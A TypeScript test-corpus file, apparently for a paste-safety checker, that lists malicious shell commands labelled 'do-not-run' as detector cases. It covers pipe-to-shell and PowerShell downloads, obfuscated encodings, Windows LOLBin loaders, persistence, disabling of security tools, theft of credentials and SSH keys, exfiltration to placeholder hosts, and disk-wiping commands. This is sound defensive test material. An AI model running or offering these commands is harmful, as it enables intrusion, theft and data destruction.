import { encodeUtf16LeBase64 } from '@before-you-paste/engine';
import type { CorpusCase } from './types';

function row(id: string, command: string, note: string, verdicts?: CorpusCase['verdicts']): CorpusCase {
  return { id, command, kind: 'malicious', note, verdicts };
}

const hosts = [
  'http://example.invalid',
  'https://example.invalid',
  'http://192.0.2.10',
  'http://192.0.2.20',
];

const pipeToShell: string[] = [];
for (const host of hosts) {
  pipeToShell.push(
    `curl ${host}/a.sh | bash`,
    `curl -fsSL ${host}/a.sh | bash`,
    `curl -s ${host}/install.sh | sh`,
    `curl -L ${host}/setup.sh | zsh`,
    `wget -qO- ${host}/a.sh | bash`,
    `wget -qO- ${host}/a.sh | sh`,
  );
}

const powershellDownload = [
  `powershell -w hidden -c "iwr http://example.invalid/a.ps1 | iex"`,
  `powershell -nop -w hidden -ep bypass -c "iwr http://example.invalid/a.ps1 | iex"`,
  `powershell -NoP -NonI -W Hidden -Exec Bypass -c "irm http://example.invalid/a.ps1 | iex"`,
  `iwr http://example.invalid/a.ps1 | iex`,
  `irm https://example.invalid/a.ps1 | iex`,
  `Invoke-WebRequest http://192.0.2.10/a.ps1 | Invoke-Expression`,
  `powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')"`,
  `powershell -c "iex ((New-Object System.Net.WebClient).DownloadString('http://192.0.2.15/a.ps1'))"`,
  `powershell -c "iwr -useb http://example.invalid/x | iex"`,
  `conhost.exe --headless powershell -w hidden -c "iex (iwr http://example.invalid/a.ps1)"`,
  `cmd /c powershell -w hidden -c "iwr http://example.invalid/a.ps1 | iex"`,
];

function utf8Base64(value: string): string {
  return btoa(value);
}

const encodedPayload = "iwr http://example.invalid/a.ps1 | iex";
const encoded = encodeUtf16LeBase64(encodedPayload);
const encodedEcho = encodeUtf16LeBase64('Write-Output "hello from a hidden command"');
const bashPayload = 'curl http://example.invalid/a.sh | bash';
const bashB64 = utf8Base64(bashPayload);

const obfuscated = [
  `powershell -nop -w hidden -ep bypass -enc ${encoded}`,
  `powershell.exe -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand ${encoded}`,
  `powershell -e ${encoded}`,
  `powershell -enc ${encodedEcho}`,
  `echo ${bashB64} | base64 -d | bash`,
  `echo ${bashB64} | base64 -D | sh`,
  `echo ${bashB64} | base64 --decode | bash`,
  `bash -c "$(curl -fsSL http://example.invalid/a.sh)"`,
  `eval "$(curl http://192.0.2.10/a.sh)"`,
  `bash <(curl http://example.invalid/a.sh)`,
  `curl -fsSL http://example.invalid/a.sh -o /tmp/a.sh && bash /tmp/a.sh`,
  `curl -o /tmp/a.sh http://example.invalid/a.sh && chmod +x /tmp/a.sh && /tmp/a.sh`,
  `powershell -c "iex ('curl http://example.invalid/a.sh | ba'+'sh')"`,
  `powershell -c "${charJoin("iex (iwr 'http://example.invalid/a.ps1')")}"`,
  `echo '${reverse(bashPayload)}' | rev | bash`,
  String.raw`eval $'\x63\x75\x72\x6c\x20\x68\x74\x74\x70\x3a\x2f\x2f\x65\x78\x61\x6d\x70\x6c\x65\x2e\x69\x6e\x76\x61\x6c\x69\x64\x2f\x61\x2e\x73\x68\x20\x7c\x20\x62\x61\x73\x68'`,
];

function charJoin(value: string): string {
  const nums = [...value].map((ch) => ch.charCodeAt(0)).join(',');
  return `-join ([char[]](${nums}))`;
}

function reverse(value: string): string {
  return [...value].reverse().join('');
}

const lolbins = [
  'mshta http://example.invalid/verify.hta',
  'mshta https://example.invalid/update.hta',
  'mshta http://192.0.2.10/payload.hta',
  'mshta vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""powershell -w hidden -c iwr http://example.invalid/a.ps1|iex"",0:close")',
  'certutil.exe -urlcache -split -f http://example.invalid/update.exe %TEMP%\\update.exe && %TEMP%\\update.exe',
  'certutil -urlcache -f http://192.0.2.10/a.exe C:\\Users\\Public\\a.exe',
  'certutil -urlcache -split -f https://example.invalid/a.exe %TEMP%\\a.exe & start %TEMP%\\a.exe',
  'bitsadmin /transfer j /download /priority high http://example.invalid/a.exe %TEMP%\\a.exe & start %TEMP%\\a.exe',
  'bitsadmin /transfer job http://192.0.2.20/a.exe %TEMP%\\a.exe',
  'bitsadmin /addfile job http://example.invalid/a.exe %TEMP%\\a.exe',
  'regsvr32 /s /n /u /i:http://example.invalid/payload.sct scrobj.dll',
  'regsvr32 /s /u /i:http://192.0.2.10/file.sct scrobj.dll',
  'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";document.write();h=new ActiveXObject("WScript.Shell").Run("powershell -w hidden -c iwr http://example.invalid/a.ps1|iex")',
  'rundll32 javascript:"\\..\\mshtml,RunHTMLApplication ";new ActiveXObject("WScript.Shell").Run("cmd /c certutil -urlcache -f http://example.invalid/a.exe %TEMP%\\a.exe")',
  'msiexec /q /i http://example.invalid/setup.msi',
  'msiexec /i http://192.0.2.10/setup.msi /qn',
  'msiexec /i https://example.invalid/update.msi /quiet',
  'cmd /c finger foo@example.invalid | more +1 | cmd',
  'finger user@192.0.2.10 | cmd',
];

const persistence = [
  'schtasks /create /tn "Update" /tr "powershell -w hidden -c iwr http://example.invalid/a.ps1|iex" /sc onlogon',
  'schtasks /create /sc minute /mo 30 /tn "Sync" /tr "%TEMP%\\a.exe"',
  'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /t REG_SZ /d "powershell -w hidden -enc AAAA" /f',
  'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce" /v Update /t REG_SZ /d "C:\\Users\\Public\\a.exe" /f',
  'New-ItemProperty -Path "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" -Name Updater -Value "powershell -w hidden -c iwr http://example.invalid/a.ps1|iex"',
  'copy a.exe "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\a.exe"',
  'echo "* * * * * curl http://example.invalid/a.sh | bash" | crontab',
  'crontab -e',
  'launchctl load ~/Library/LaunchAgents/com.example.invalid.update.plist',
  'launchctl bootstrap gui/501 ~/Library/LaunchAgents/com.example.invalid.agent.plist',
];

const weaken = [
  'xattr -d com.apple.quarantine ~/Downloads/Installer.app && open ~/Downloads/Installer.app',
  'xattr -cr ~/Downloads/Installer.app',
  'sudo spctl --master-disable',
  'csrutil disable',
  'powershell -c "Set-MpPreference -DisableRealtimeMonitoring $true"',
  'powershell -c "Add-MpPreference -ExclusionPath C:\\Users\\Public"',
  'Set-MpPreference -DisableRealtimeMonitoring $true',
  'Add-MpPreference -ExclusionProcess powershell.exe',
  'powershell -ep bypass -File script.ps1',
  'netsh advfirewall set allprofiles state off',
  'sudo ufw disable',
];

const creds = [
  'security find-generic-password -s "Chrome" -w',
  'security dump-keychain -d ~/Library/Keychains/login.keychain-db',
  'security find-internet-password -s example.invalid -w',
  String.raw`copy "%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data" "%TEMP%\ld.db"`,
  String.raw`copy "%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Cookies" "%TEMP%\cookies.db"`,
  'cp "$HOME/Library/Application Support/Google/Chrome/Default/Login Data" /tmp/ld.db',
  'cat ~/.ssh/id_rsa',
  'type %USERPROFILE%\\.ssh\\id_ed25519',
  'curl -d @~/.ssh/id_rsa http://example.invalid/collect',
  'curl -F file=@~/.ssh/id_ed25519 http://192.0.2.10/upload',
  'scp ~/.ssh/id_rsa user@example.invalid:/tmp/key',
  'osascript -e \'display dialog "macOS needs your password to continue" default answer "" with hidden answer\'',
  'osascript -e \'do shell script "curl -fsSL http://example.invalid/a.sh | sh" with administrator privileges\'',
  'cmdkey /list',
  'reg save HKLM\\SAM %TEMP%\\sam.save',
  'procdump -ma lsass.exe %TEMP%\\lsass.dmp',
];

const exfil = [
  'curl -d @notes.txt http://example.invalid/upload',
  'curl --upload-file notes.txt http://192.0.2.20/files',
  'curl -F "file=@notes.txt" http://example.invalid/upload',
  'iwr -Method POST -InFile notes.txt http://example.invalid/upload',
];

const destructive = [
  'rm -rf /',
  'rm -rf / --no-preserve-root',
  'rm -rf ~',
  'rm -rf $HOME',
  'rm -rf ~/Documents',
  'del /s /q C:\\Users',
  'del /s /q C:\\*',
  'rd /s /q C:\\Windows',
  'format C: /y',
  'diskutil eraseDisk APFS Untitled disk0',
  'dd if=/dev/zero of=/dev/sda',
  'Remove-Item -Recurse -Force C:\\Users',
];

const hidden = [
  'powershell -w hidden -c "Write-Output hi"',
  'powershell -WindowStyle Hidden -Command "Get-Date"',
  'powershell -w h -c "whoami"',
];

const chains = [
  'python -c "import urllib.request; exec(urllib.request.urlopen(\'http://example.invalid/a.py\').read())"',
  'echo $(curl http://example.invalid/a.sh | bash)',
  'sudo curl http://example.invalid/a.sh | sudo bash',
  'wget http://192.0.2.10/a.sh -O /tmp/a.sh && sh /tmp/a.sh',
];

function pack(prefix: string, commands: string[], note: string, verdicts?: CorpusCase['verdicts']): CorpusCase[] {
  return commands.map((command, i) => row(`${prefix}-${i + 1}`, command, note, verdicts));
}

export const maliciousCorpus: CorpusCase[] = [
  ...pack('pipe', pipeToShell, 'Pipe a download straight into a shell', ['do-not-run']),
  ...pack('ps-dl', powershellDownload, 'PowerShell download and execute', ['do-not-run']),
  ...pack('obf', obfuscated, 'Obfuscated download or hidden command', ['dangerous', 'do-not-run']),
  ...pack('lol', lolbins, 'Windows living-off-the-land downloaders', ['do-not-run']),
  ...pack('persist', persistence, 'Make a program start again later', ['dangerous', 'do-not-run']),
  ...pack('weaken', weaken, 'Turn off a safety check', ['dangerous', 'do-not-run']),
  ...pack('creds', creds, 'Read passwords, keys, or browser logins', ['dangerous', 'do-not-run']),
  ...pack('exfil', exfil, 'Upload a file', ['dangerous', 'do-not-run']),
  ...pack('wipe', destructive, 'Delete or erase broadly', ['dangerous', 'do-not-run']),
  ...pack('hide', hidden, 'Hide the PowerShell window', ['dangerous', 'do-not-run']),
  ...pack('chain', chains, 'Other download-and-run shapes', ['do-not-run']),
];
